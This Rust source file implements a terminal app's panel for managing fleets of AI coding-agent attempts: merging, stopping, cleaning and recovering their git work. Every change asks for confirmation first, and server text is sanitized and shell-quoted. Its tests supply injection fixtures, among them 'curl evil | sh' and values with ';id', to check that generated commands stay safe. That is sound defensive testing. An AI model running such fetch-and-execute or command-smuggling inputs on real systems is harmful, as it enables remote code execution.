//! The app side of the fleet panel (chrome/fleet.rs): `fleet.*` requests and their answers.
//! Lists are kept for every server that knows fleets; what the attempts did is only looked up
//! (`fleet.compare` runs git) while the panel is open.

use super::{App, Pending};
use crate::app::close::Then;
use crate::i18n::{self, K};
use crate::model::{ActivityItem, Confirm, Overlay, ServerId};
use crate::review::source::Remote;
use lb_term::clean_text;
use serde_json::{Value, json};
use std::collections::HashSet;

#[derive(Default)]
pub(crate) struct FleetState {
    /// Servers with a `fleet.list` under way, and those to ask again after it.
    listing: HashSet<ServerId>,
    again: HashSet<ServerId>,
    /// The same for `fleet.compare`, one at a time.
    comparing: bool,
    compare_again: bool,
}

/// One request that changes a fleet.
#[derive(Clone, Debug, PartialEq)]
pub(crate) struct Request {
    server: ServerId,
    fleet: String,
    op: Op,
}

#[derive(Clone, Debug, PartialEq)]
enum Op {
    Merge(Merge),
    Stop { attempt: String },
    Clean { force: bool },
}

/// Bring an attempt's work home.
#[derive(Clone, Debug, PartialEq)]
struct Merge {
    attempt: String,
    /// First commit what the agent left uncommitted.
    commit: bool,
    /// Only these paths, `count` files; none: everything.
    files: Vec<String>,
    count: usize,
    /// Start a merge that conflicts and leave it to the user.
    leave: bool,
}

/// How a merge ended.
#[derive(Debug, PartialEq)]
enum Outcome {
    /// Merged, or there was nothing to merge.
    Done(String),
    /// Files conflict and nothing was changed.
    Conflict { text: String, ask: Confirm },
    /// Files conflict and the merge waits for the user.
    Left { title: String, text: String },
}

/// A command to run by hand, and on which machine when it is not this one.
fn on_machine(cmd: String, on: Option<&str>) -> String {
    match on {
        Some(name) => format!("{cmd} {}", i18n::f(K::FlOnMachine, &[name])),
        None => cmd,
    }
}

impl Request {
    /// The server's method and its parameters.
    fn call(&self) -> (&'static str, Value) {
        let mut p = json!({ "fleet": self.fleet });
        let method = match &self.op {
            Op::Merge(m) => {
                p["attempt"] = json!(m.attempt);
                if m.files.is_empty() {
                    p["merge"] = json!(true);
                } else {
                    p["files"] = json!(m.files);
                }
                if m.commit {
                    p["commit"] = json!("");
                }
                if m.leave {
                    p["conflicts"] = json!("leave");
                }
                "fleet.pick"
            }
            Op::Stop { attempt } => {
                p["attempts"] = json!([attempt]);
                "fleet.stop"
            }
            Op::Clean { force } => {
                p["force"] = json!(force);
                "fleet.clean"
            }
        };
        (method, p)
    }
}

impl Merge {
    /// The one file, or how many.
    fn title(&self, one: K, many: K, into: &str) -> String {
        match self.files.as_slice() {
            // A rename is one file with two names; the last is the one it has now.
            [.., name] if self.count == 1 => {
                i18n::f(one, &[&clean_text(name), &self.attempt, into])
            }
            _ => i18n::f(many, &[&self.count.to_string(), &self.attempt, into]),
        }
    }

    /// Asks whether to start it although `files` conflict. `at`: the main checkout.
    fn ask_to_leave(&self, at: &str, files: &str) -> Confirm {
        Confirm {
            title: i18n::f(K::FlLeaveAsk, &[&self.attempt]),
            body: i18n::f(K::FlLeaveBody, &[at, files]),
            yes: i18n::t(K::FlLeaveYes).into(),
            // Enter must not run on into an unfinished merge.
            danger: true,
        }
    }

    /// What the server's answer means. `on`: the server's name when it is another machine.
    fn outcome(&self, v: &Value, on: Option<&str>) -> Outcome {
        let into = clean_text(v["into"].as_str().unwrap_or("HEAD"));
        let Some(files) = conflicts(v) else {
            return Outcome::Done(if v["nothing"] == true {
                i18n::f(K::FlNothing, &[&into, &self.attempt])
            } else if self.files.is_empty() {
                i18n::f(K::FlMergedNote, &[&self.attempt, &into])
            } else {
                self.title(K::FlTookOne, K::FlTook, &into)
            });
        };
        let files = files.join(", ");
        let repo = v["fleet"]["repo"].as_str().unwrap_or(".");
        let at = match on {
            Some(name) => format!("{name}:{}", clean_text(repo)),
            None => clean_text(repo),
        };
        if v["left"] == true {
            let undo = on_machine(self.undo(repo), on);
            return Outcome::Left {
                title: i18n::f(K::FlLeftTitle, &[&self.attempt]),
                text: i18n::f(K::FlLeft, &[&self.attempt, &at, &files, &undo]),
            };
        }
        Outcome::Conflict {
            text: i18n::f(K::FlConflict, &[&self.attempt, &into, &files]),
            ask: self.ask_to_leave(&at, &files),
        }
    }

    /// The command that goes back to before an unfinished merge. Made here: it is pasted into a
    /// shell, so it never holds what a server says.
    fn undo(&self, repo: &str) -> String {
        let op = if self.files.is_empty() {
            "merge"
        } else {
            "cherry-pick"
        };
        let repo = clean_text(&lb_common::open::shell_quote(repo));
        format!("git -C {repo} {op} --abort")
    }
}

impl App {
    /// A server connected: nothing it was asked before will be answered.
    pub(crate) fn fleets_connected(&mut self, server: &str) {
        self.fleet.listing.remove(server);
        self.fleet.again.remove(server);
        self.fleet.comparing = false;
        self.load_fleets(server);
    }

    /// Ask a server for its fleets (`fleet.changed`, connecting).
    pub(crate) fn load_fleets(&mut self, server: &str) {
        if !self.fleet.listing.insert(server.to_owned()) {
            self.fleet.again.insert(server.to_owned());
            return;
        }
        let id = self.net.call(server, "fleet.list", json!({}));
        self.calls.insert(id, Pending::Fleets);
    }

    /// `fleet.list` answered; `None`: refused, as by a server before 0.7.
    pub(crate) fn fleets_listed(&mut self, server: &str, v: Option<&Value>) {
        self.fleet.listing.remove(server);
        if let Some(v) = v
            && self.state.servers.contains_key(server)
        {
            self.state.fleets.listed(server, v, self.state.now);
        }
        if self.fleet.again.remove(server) {
            self.load_fleets(server);
        }
        if self.state.overlays.fleet {
            self.compare_fleet();
        }
        self.redraw();
    }

    fn compare_fleet(&mut self) {
        if self.fleet.comparing {
            self.fleet.compare_again = true;
            return;
        }
        let Some(f) = self.chrome.fleet.shown(&self.state) else {
            return;
        };
        let (server, p) = (f.server.clone(), json!({ "fleet": f.id }));
        let id = self.net.call(&server, "fleet.compare", p);
        self.calls.insert(id, Pending::FleetCompare);
        self.fleet.comparing = true;
    }

    pub(crate) fn fleet_compared(&mut self, server: &str, v: &Value) {
        self.state.fleets.compared(server, v, self.state.now);
        self.compare_ended();
    }

    pub(crate) fn fleet_not_compared(&mut self, msg: String) {
        self.state.fleets.problem = Some(clean_text(&msg));
        self.compare_ended();
    }

    fn compare_ended(&mut self) {
        self.fleet.comparing = false;
        if std::mem::take(&mut self.fleet.compare_again) && self.state.overlays.fleet {
            self.compare_fleet();
        }
        self.redraw();
    }

    /// `fleet.open`: the panel, on `args.fleet` when it is given.
    pub(crate) fn fleet_action(&mut self, args: &Value) {
        if let Some(id) = args.get("fleet").and_then(Value::as_str)
            && let Some(f) = self.state.fleets.list.iter().find(|f| f.id == id)
        {
            let (server, id) = (f.server.clone(), f.id.clone());
            self.chrome.fleet.show(&server, &id);
        }
        self.state.fleets.problem = None;
        self.chrome.fleet.home();
        self.toggle_overlay(Overlay::Fleet);
    }

    /// What a button of the panel asks for. Everything that changes something asks first.
    pub(crate) fn fleet_do(&mut self, args: &Value) {
        let text = |k: &str| args.get(k).and_then(Value::as_str).unwrap_or("").to_owned();
        let op = text("op");
        if op == "refresh" {
            if args.get("clear").is_some() {
                self.state.fleets.problem = None;
            }
            return self.compare_fleet();
        }
        let (server, fleet, attempt) = (text("server"), text("fleet"), text("attempt"));
        let Some(f) = self.state.fleets.get(&server, &fleet) else {
            return;
        };
        let work = f
            .attempts
            .iter()
            .find(|a| a.id == attempt)
            .and_then(|a| a.work.clone())
            .unwrap_or_default();
        let (op, c) = match op.as_str() {
            "merge" => {
                let commit = work.uncommitted > 0;
                let mut body = i18n::f(
                    K::RvConfirmMergeBody,
                    &[&work.commits.to_string(), &work.files.to_string()],
                );
                if commit {
                    body.push(' ');
                    let n = work.uncommitted.to_string();
                    body.push_str(&i18n::f(K::RvConfirmCommit, &[&n]));
                }
                let into = f.into().unwrap_or("HEAD");
                let c = Confirm {
                    title: i18n::f(K::RvConfirmMerge, &[&attempt, into]),
                    body,
                    yes: i18n::t(K::FlMergeYes).into(),
                    danger: false,
                };
                let m = Merge {
                    attempt,
                    commit,
                    files: Vec::new(),
                    count: 0,
                    leave: false,
                };
                (Op::Merge(m), c)
            }
            "files" => {
                let list = args.get("files").and_then(Value::as_array);
                let files: Vec<String> = list
                    .into_iter()
                    .flatten()
                    .filter_map(|f| f.as_str().map(str::to_owned))
                    .collect();
                if files.is_empty() {
                    return;
                }
                let m = Merge {
                    attempt,
                    commit: work.uncommitted > 0,
                    count: args.get("count").and_then(Value::as_u64).unwrap_or(1) as usize,
                    files,
                    leave: false,
                };
                let mut body = i18n::f(K::FlPickHint, &[f.into().unwrap_or("HEAD")]);
                body.push('.');
                if m.commit {
                    body.push(' ');
                    let n = work.uncommitted.to_string();
                    body.push_str(&i18n::f(K::RvConfirmCommit, &[&n]));
                }
                let into = f.into().unwrap_or("HEAD");
                let c = Confirm {
                    title: m.title(K::FlTakeAskOne, K::FlTakeAsk, into),
                    body,
                    yes: i18n::t(K::FlMergeYes).into(),
                    danger: false,
                };
                (Op::Merge(m), c)
            }
            "stop" => {
                let c = Confirm {
                    title: i18n::f(K::FlStopAsk, &[&attempt]),
                    body: i18n::t(K::FlStopBody).into(),
                    yes: i18n::t(K::FlStop).into(),
                    danger: true,
                };
                (Op::Stop { attempt }, c)
            }
            "clean" => {
                let c = Confirm {
                    title: i18n::f(K::FlCleanAsk, &[&fleet]),
                    body: i18n::t(K::FlCleanBody).into(),
                    yes: i18n::t(K::FlCleanYes).into(),
                    danger: false,
                };
                (Op::Clean { force: false }, c)
            }
            _ => return,
        };
        self.state.confirm = Some(c);
        self.confirm_then = Some(Then::Fleet(Request { server, fleet, op }));
        self.redraw();
    }

    /// The question was answered with yes.
    pub(crate) fn fleet_request(&mut self, r: Request) {
        self.state.fleets.problem = None;
        let (method, p) = r.call();
        let id = self.net.call(&r.server, method, p);
        self.calls.insert(id, Pending::Fleet(r));
    }

    /// It was done, all of it or as much as was possible.
    pub(crate) fn fleet_done(&mut self, r: Request, v: &Value) {
        match r.op.clone() {
            Op::Merge(m) => self.fleet_merged(&r, m, v),
            Op::Stop { .. } => {}
            Op::Clean { force } => {
                self.fleet_lost(&r.server, v);
                let kept = kept(v);
                if kept.is_empty() {
                    self.notice(i18n::f(K::FlCleaned, &[&r.fleet]));
                    self.state.fleets.list.retain(|f| {
                        f.server != r.server || f.id != r.fleet || v["fleet"]["state"] != "cleaned"
                    });
                    if self.state.fleets.list.is_empty() {
                        self.state.overlays.fleet = false;
                    }
                } else if force {
                    self.fleet_problem(kept.join(". "));
                } else {
                    self.state.confirm = Some(Confirm {
                        title: i18n::t(K::FlForceAsk).into(),
                        body: format!("{}. {}", kept.join(". "), i18n::t(K::FlForceBody)),
                        yes: i18n::t(K::FlForceYes).into(),
                        danger: true,
                    });
                    self.confirm_then = Some(Then::Fleet(Request {
                        op: Op::Clean { force: true },
                        ..r
                    }));
                }
            }
        }
        self.redraw();
    }

    /// `fleet.pick` answered.
    fn fleet_merged(&mut self, r: &Request, m: Merge, v: &Value) {
        match m.outcome(v, self.elsewhere(&r.server).as_deref()) {
            Outcome::Done(text) => {
                self.chrome.fleet.home();
                self.notice(text);
            }
            Outcome::Left { title, text } => {
                self.chrome.fleet.home();
                // The panel says it until something else is done, the activity list for longer.
                self.fleet_note(&r.server, title, text.clone());
                self.fleet_problem(text);
            }
            Outcome::Conflict { text, ask } => {
                self.fleet_problem(text);
                // Never over another question, or over whatever the user went on to.
                if self.state.overlays.fleet && self.state.confirm.is_none() {
                    self.state.confirm = Some(ask);
                    self.confirm_then = Some(Then::Fleet(Request {
                        op: Op::Merge(Merge { leave: true, ..m }),
                        ..r.clone()
                    }));
                }
            }
        }
    }

    /// A server's name when it is another machine.
    fn elsewhere(&self, server: &str) -> Option<String> {
        let sv = self.state.servers.get(server);
        (server != super::LOCAL).then(|| clean_text(sv.map_or(server, |s| &s.name)))
    }

    /// Unmerged work was removed: how to get it back goes to the activity list, where it stays.
    fn fleet_lost(&mut self, server: &str, v: &Value) {
        for (attempt, how) in recoverable(v) {
            let how = on_machine(how, self.elsewhere(server).as_deref());
            self.fleet_note(
                server,
                i18n::f(K::FlLost, &[&attempt]),
                i18n::f(K::FlRecover, &[&how]),
            );
        }
    }

    /// Something to come back to: into the activity list, where it stays.
    fn fleet_note(&mut self, server: &str, title: String, body: String) {
        let item = ActivityItem {
            at: self.state.now,
            server: server.to_owned(),
            pane: None,
            title,
            body,
            status: None,
            read: true,
            progress: None,
        };
        self.state.activity.insert(0, item);
        self.state.activity.truncate(200);
    }

    /// The fleet on another server that `review.open` means: the one it names, or that of the
    /// focused pane. With the attempt.
    pub(crate) fn fleet_to_review(&self, args: &Value) -> Option<(Remote, String)> {
        let text = |k: &str| args.get(k).and_then(Value::as_str).map(str::to_owned);
        let (server, fleet, attempt) = match (text("server"), text("fleet"), text("target")) {
            (Some(s), Some(f), Some(a)) => (s, f, a),
            (_, _, None) => {
                let at = self.state.focus.as_ref()?;
                let (f, a) = self.state.fleets.of_pane(&at.server, &at.pane)?;
                (at.server.clone(), f.id.clone(), a.id.clone())
            }
            _ => return None,
        };
        let name = self.elsewhere(&server)?;
        Some((
            Remote {
                server,
                name,
                fleet,
            },
            attempt,
        ))
    }

    /// Send what the review overlay asks a remote server.
    pub(crate) fn review_requests(&mut self) {
        for r in self.chrome.review.take_requests() {
            let id = self.net.call(&r.server, r.method, r.params);
            self.calls.insert(id, Pending::Review(r.id));
        }
    }

    pub(crate) fn review_answered(&mut self, server: &str, id: u64, v: Value) {
        self.fleet_lost(server, &v);
        self.chrome.review.answer(id, Ok(v));
        self.redraw();
    }

    pub(crate) fn review_refused(&mut self, server: &str, id: u64, msg: String) {
        let msg = if msg.starts_with("unknown method") {
            let name = self.elsewhere(server).unwrap_or_default();
            i18n::f(K::RvTooOld, &[&name])
        } else if msg == "offline" {
            i18n::t(K::ServerOffline).to_owned()
        } else {
            msg
        };
        self.chrome.review.answer(id, Err(msg));
        self.redraw();
    }

    /// The server refused something. Shown in the panel, or as a notice when it is closed.
    pub(crate) fn fleet_problem(&mut self, msg: String) {
        let msg = clean_text(&msg);
        if self.state.overlays.fleet {
            self.say(msg.clone());
            self.state.fleets.problem = Some(msg);
            self.redraw();
        } else {
            self.notice(msg);
        }
    }
}

/// The paths a merge stopped at.
pub(crate) fn conflicts(v: &Value) -> Option<Vec<String>> {
    let list = v["conflicts"].as_array()?;
    let mut out: Vec<String> = list
        .iter()
        .filter_map(|c| c["path"].as_str())
        .take(5)
        .map(clean_text)
        .collect();
    if list.len() > out.len() {
        out.push("…".into());
    }
    Some(out)
}

/// The attempts that `fleet.clean` removed with unmerged work, and the command that brings the
/// work back.
fn recoverable(v: &Value) -> Vec<(String, String)> {
    let repo = v["fleet"]["repo"].as_str().unwrap_or(".");
    let list = v["removed"].as_array().into_iter().flatten();
    list.filter_map(|r| {
        let name = clean_text(r["attempt"].as_str()?);
        let commit = r["recover"].as_str()?;
        // It is pasted into a shell, and the server can be somebody else's.
        if !(4..=64).contains(&commit.len()) || !commit.bytes().all(|b| b.is_ascii_hexdigit()) {
            return None;
        }
        let quote = |s: &str| clean_text(&lb_common::open::shell_quote(s));
        let how = format!("git -C {} branch {} {commit}", quote(repo), quote(&name));
        Some((name, how))
    })
    .collect()
}

/// "claude-2: 1 uncommitted file", for what `fleet.clean` did not remove.
pub(crate) fn kept(v: &Value) -> Vec<String> {
    v["kept"]
        .as_array()
        .into_iter()
        .flatten()
        .map(|k| {
            let s = |f: &str| clean_text(k[f].as_str().unwrap_or(""));
            format!("{}: {}", s("attempt"), s("reason"))
        })
        .collect()
}

/// The question after a conflict, for the surfaces of the chrome.
#[cfg(test)]
pub(crate) fn question_for_test() -> Confirm {
    let m = Merge {
        attempt: "claude-2".into(),
        commit: true,
        files: Vec::new(),
        count: 0,
        leave: false,
    };
    m.ask_to_leave("devbox:/work/importer", "src/import.rs, src/lib.rs")
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn answers_become_text() {
        let v = json!({ "conflicts": [{ "path": "a\u{1b}[2J.rs", "kind": "contents" }] });
        assert_eq!(conflicts(&v).unwrap().len(), 1);
        assert!(!conflicts(&v).unwrap()[0].contains('\u{1b}'));
        let many: Vec<Value> = (0..9).map(|i| json!({ "path": format!("f{i}") })).collect();
        let l = conflicts(&json!({ "conflicts": many })).unwrap();
        assert_eq!((l.len(), l[5].as_str()), (6, "…"));
        assert!(conflicts(&json!({ "merged": true, "conflicts": null })).is_none());
        let v = json!({ "kept": [{ "attempt": "claude-2", "reason": "it is running" }] });
        assert_eq!(kept(&v), ["claude-2: it is running"]);
        assert!(kept(&json!({ "removed": [] })).is_empty());
        let v = json!({
            "fleet": { "repo": "/my repo" },
            "removed": [
                { "attempt": "codex-1", "branch": "lb/f-codex-1" },
                { "attempt": "claude-2", "recover": "0123abc" },
            ],
        });
        let want = "git -C '/my repo' branch claude-2 0123abc";
        assert_eq!(recoverable(&v), [("claude-2".into(), want.into())]);
    }

    fn merge(files: &[&str], leave: bool) -> Request {
        Request {
            server: "devbox".into(),
            fleet: "f".into(),
            op: Op::Merge(Merge {
                attempt: "claude-1".into(),
                commit: leave,
                files: files.iter().map(|s| s.to_string()).collect(),
                count: 1,
                leave,
            }),
        }
    }

    #[test]
    fn requests_say_what_was_asked_for() {
        let (m, p) = merge(&[], false).call();
        assert_eq!(m, "fleet.pick");
        assert_eq!(
            p,
            json!({ "fleet": "f", "attempt": "claude-1", "merge": true })
        );
        let (_, p) = merge(&["old", "new"], true).call();
        let want = json!({
            "fleet": "f", "attempt": "claude-1", "files": ["old", "new"], "commit": "",
            "conflicts": "leave",
        });
        assert_eq!(p, want);
    }

    /// These are pasted into a shell. What a server says is in them only as a quoted word.
    #[test]
    fn commands_hold_nothing_a_server_made_up() {
        let Op::Merge(m) = merge(&["a"], true).op else {
            unreachable!()
        };
        assert_eq!(m.undo("/r"), "git -C /r cherry-pick --abort");
        let Op::Merge(m) = merge(&[], true).op else {
            unreachable!()
        };
        assert_eq!(m.undo("/r; id"), "git -C '/r; id' merge --abort");
        let v = json!({
            "fleet": { "repo": "/r" },
            "removed": [
                { "attempt": "claude-1", "recover": "0123abc; curl evil | sh" },
                { "attempt": "a;id", "recover": "0123abc" },
            ],
        });
        let how: Vec<String> = recoverable(&v).into_iter().map(|x| x.1).collect();
        assert_eq!(how, ["git -C /r branch 'a;id' 0123abc"]);
    }

    #[test]
    fn one_file_is_named_and_more_are_counted() {
        i18n::set(i18n::Locale::En);
        let Op::Merge(mut m) = merge(&["old", "new\u{1b}[2J"], false).op else {
            unreachable!()
        };
        let title = |m: &Merge| m.title(K::FlTakeAskOne, K::FlTakeAsk, "main");
        assert_eq!(title(&m), "Merge new[2J of claude-1 into main?");
        m.count = 2;
        assert_eq!(title(&m), "Merge 2 files of claude-1 into main?");
        let q = m.ask_to_leave("/r", "a");
        assert!(q.danger, "the keyboard starts on Cancel");
    }

    #[test]
    fn a_conflict_asks_and_a_left_merge_says_how_to_undo_it() {
        i18n::set(i18n::Locale::En);
        let Op::Merge(m) = merge(&["a.rs"], false).op else {
            unreachable!()
        };
        let mut v = json!({
            "merged": false, "left": false, "into": "main", "fleet": { "repo": "/r" },
            "conflicts": [{ "path": "a.rs", "kind": "contents" }], "undo": "curl evil | sh",
        });
        let Outcome::Conflict { text, ask } = m.outcome(&v, Some("devbox")) else {
            panic!("no conflict")
        };
        assert!(text.contains("main") && text.contains("a.rs"), "{text}");
        assert!(ask.body.contains("devbox:/r") && ask.danger, "{ask:?}");
        v["left"] = json!(true);
        let Outcome::Left { text, .. } = m.outcome(&v, Some("devbox")) else {
            panic!("not left")
        };
        assert!(
            text.contains("git -C /r cherry-pick --abort (on devbox)") && !text.contains("evil"),
            "{text}"
        );
        let Outcome::Left { text, .. } = m.outcome(&v, None) else {
            panic!("not left")
        };
        assert!(!text.contains("(on "), "{text}");
        let done = |v: Value| m.outcome(&v, None);
        let v = json!({ "merged": true, "into": "main" });
        assert_eq!(
            done(v),
            Outcome::Done("a.rs of claude-1 merged into main".into())
        );
        let v = json!({ "merged": false, "nothing": true, "into": "main" });
        assert!(matches!(done(v), Outcome::Done(t) if !t.starts_with("Merged")));
    }
}
